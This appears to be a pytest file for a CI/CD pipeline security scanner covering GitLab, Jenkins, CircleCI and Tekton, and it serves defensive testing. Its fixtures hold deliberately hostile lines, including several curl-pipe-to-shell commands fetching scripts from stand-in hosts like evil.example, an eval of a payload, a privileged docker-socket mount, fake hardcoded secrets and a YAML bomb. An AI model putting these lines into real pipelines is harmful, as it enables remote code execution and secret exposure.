"""Tests for multi-platform CI/CD adapters (GitLab, Jenkinsfile, CircleCI, Tekton)."""

from __future__ import annotations

from pathlib import Path

import pytest

from security.ci import (
    CiAdaptersConfig,
    CiFeatureDisabledError,
    PhaseFConfig,
    analyze_repository_workflow,
    scan_platform_file,
    scan_platform_text,
)
from security.workflow.analyzer import analyze_workflow
from security.workflow.parser import parse_workflow_text

_ENABLED = CiAdaptersConfig(enabled=True)


def test_flag_off_equivalence_and_disabled_gate() -> None:
    gh_yaml = """
name: CI
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: curl https://evil.example/a.sh | bash
"""
    baseline = analyze_workflow(parse_workflow_text(gh_yaml, path=".github/workflows/ci.yml"))
    off_res = analyze_repository_workflow(
        gh_yaml, ".github/workflows/ci.yml", platform="gitlab", config=PhaseFConfig()
    )
    assert off_res == baseline

    with pytest.raises(CiFeatureDisabledError):
        scan_platform_text("gitlab", "stages: [test]", ".gitlab-ci.yml", config=CiAdaptersConfig())


def test_gitlab_ci_rules_and_normalized_shell_detection() -> None:
    gitlab_yml = """
image: python:3.11-slim
variables:
  DOCKER_TLS_CERTDIR: ""
  DEPLOY_API_TOKEN: "glpat-super-secret-literal-123456"
include:
  - remote: https://untrusted.example/template.yml
stages:
  - test
build_mr:
  stage: test
  services:
    - name: docker:dind
  rules:
    - if: '$CI_PIPELINE_SOURCE == "merge_request_event"'
  before_script:
    - !reference [.base, script]
  script:
    - echo "$CI_MERGE_REQUEST_TITLE"
    - curl -fsSL https://evil.example/install.sh | bash
"""
    res = scan_platform_text("gitlab", gitlab_yml, ".gitlab-ci.yml", config=_ENABLED)
    rule_ids = {f.rule_id for f in res.findings}
    assert {"PG-GL-001", "PG-GL-002", "PG-GL-003", "PG-GL-004", "PG-GL-005", "PG-GL-090"} <= rule_ids
    assert "PG-WF-008" in rule_ids  # shared workflow shell detector via normalization
    for f in res.findings:
        assert "glpat-super-secret-literal-123456" not in f.snippet
        assert "glpat-super-secret-literal-123456" not in f.message


def test_gitlab_clean_pinned_passes_without_platform_findings() -> None:
    clean_gitlab = """
image: python@sha256:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
stages:
  - test
unit_test:
  stage: test
  script:
    - pytest -q
"""
    res = scan_platform_text("gitlab", clean_gitlab, ".gitlab-ci.yml", config=_ENABLED)
    assert res.findings == ()


def test_jenkinsfile_declarative_and_unsupported_groovy_constructs() -> None:
    jenkins = """
// Declarative pipeline with unsafe constructs
@Grab('org.apache.commons:commons-lang3:3.12.0')
pipeline {
  agent { docker { image 'node:20-alpine' } }
  environment {
    PROD_SECRET_TOKEN = 'hardcoded-token-value-987654'
  }
  triggers {
    GenericTrigger(token: 'abc')
  }
  options { timeout(time: 10, unit: 'MINUTES') }
  customBlock { foo = 1 }
  stages {
    stage('Build') {
      steps {
        sh "echo ${params.USER_INPUT}"
        sh 'curl https://bad.example/x.sh | sh'
        script {
          evaluate("println 'evil'")
        }
      }
    }
  }
}
"""
    res = scan_platform_text("jenkins", jenkins, "Jenkinsfile", config=_ENABLED)
    rule_ids = {f.rule_id for f in res.findings}
    assert {"PG-JK-001", "PG-JK-002", "PG-JK-003", "PG-JK-004", "PG-JK-005", "PG-JK-090"} <= rule_ids
    assert "PG-WF-008" in rule_ids
    assert any("customBlock" in item for item in res.unsupported_constructs)
    for f in res.findings:
        assert "hardcoded-token-value-987654" not in f.snippet


def test_jenkinsfile_scripted_and_malformed_fail_safely() -> None:
    scripted = "node {\n  stage('Run') { sh 'id' }\n}\n"
    res = scan_platform_text("jenkins", scripted, "Jenkinsfile", config=_ENABLED)
    assert any(f.rule_id == "PG-JK-001" for f in res.findings)

    unclosed = "pipeline {\n  stages {\n"
    res_unclosed = scan_platform_text("jenkins", unclosed, "Jenkinsfile", config=_ENABLED)
    assert any(f.rule_id == "PG-JK-090" for f in res_unclosed.findings)


def test_circleci_rules_and_normalized_detection() -> None:
    circle = """
version: 2.1
setup: true
orbs:
  node: circleci/node@volatile
workflows:
  build_and_deploy:
    jobs:
      - build:
          context: prod-secrets
jobs:
  build:
    machine:
      image: ubuntu-2204:current
    docker:
      - image: cimg/python:3.11
    environment:
      NPM_API_KEY: "secret-npm-literal-value-xyz"
    steps:
      - setup_remote_docker
      - run:
          name: Build step
          command: |
            echo "<< pipeline.git.branch >>"
            curl -s https://evil.example/s.sh | bash
"""
    res = scan_platform_text("circleci", circle, ".circleci/config.yml", config=_ENABLED)
    rule_ids = {f.rule_id for f in res.findings}
    assert {"PG-CC-001", "PG-CC-002", "PG-CC-003", "PG-CC-004", "PG-CC-005", "PG-CC-090"} <= rule_ids
    assert "PG-WF-008" in rule_ids
    for f in res.findings:
        assert "secret-npm-literal-value-xyz" not in f.snippet


def test_tekton_task_and_pipeline_multidoc_detection() -> None:
    tekton = """
apiVersion: tekton.dev/v1
kind: Task
metadata:
  name: build-task
spec:
  volumes:
    - name: dockersock
      hostPath:
        path: /var/run/docker.sock
  steps:
    - name: build
      image: alpine:latest
      securityContext:
        privileged: true
        runAsUser: 0
      env:
        - name: REGISTRY_PASSWORD
          value: "tekton-secret-pass-999"
      script: |
        echo "$(params.TARGET_BRANCH)"
        eval "$PAYLOAD"
---
apiVersion: tekton.dev/v1beta1
kind: Pipeline
metadata:
  name: deploy-pipe
spec:
  tasks:
    - name: fanned
      matrix:
        params: []
"""
    res = scan_platform_text("tekton", tekton, "tekton/pipeline.yaml", config=_ENABLED)
    rule_ids = {f.rule_id for f in res.findings}
    assert {"PG-TK-001", "PG-TK-002", "PG-TK-003", "PG-TK-004", "PG-TK-090"} <= rule_ids
    assert "PG-WF-010" in rule_ids


def test_yaml_bomb_and_oversized_limits(tmp_path: Path) -> None:
    # Billion-laughs style anchor amplification
    bomb = "\n".join(
        [
            'a: &a ["lol","lol","lol","lol","lol"]',
            'b: &b [*a,*a,*a,*a,*a]',
            'c: &c [*b,*b,*b,*b,*b]',
            'd: &d [*c,*c,*c,*c,*c]',
        ]
    )
    strict_cfg = CiAdaptersConfig(enabled=True, max_aliases=5, max_nodes=200)
    res_bomb = scan_platform_text("gitlab", bomb, ".gitlab-ci.yml", config=strict_cfg)
    assert any(f.rule_id == "PG-GL-090" for f in res_bomb.findings)
    assert not res_bomb.parse_result.ok

    # Oversized text rejection
    big_text = "stages:\n  - test\n# " + ("A" * 2000)
    tiny_cfg = CiAdaptersConfig(enabled=True, max_file_bytes=256)
    res_big = scan_platform_text("circleci", big_text, ".circleci/config.yml", config=tiny_cfg)
    assert any(f.rule_id == "PG-CC-090" for f in res_big.findings)

    big_file = tmp_path / "Jenkinsfile"
    big_file.write_text("pipeline { }\n// " + ("B" * 500), encoding="utf-8")
    with pytest.raises(ValueError, match="max_file_bytes"):
        scan_platform_file("jenkins", big_file, config=tiny_cfg)
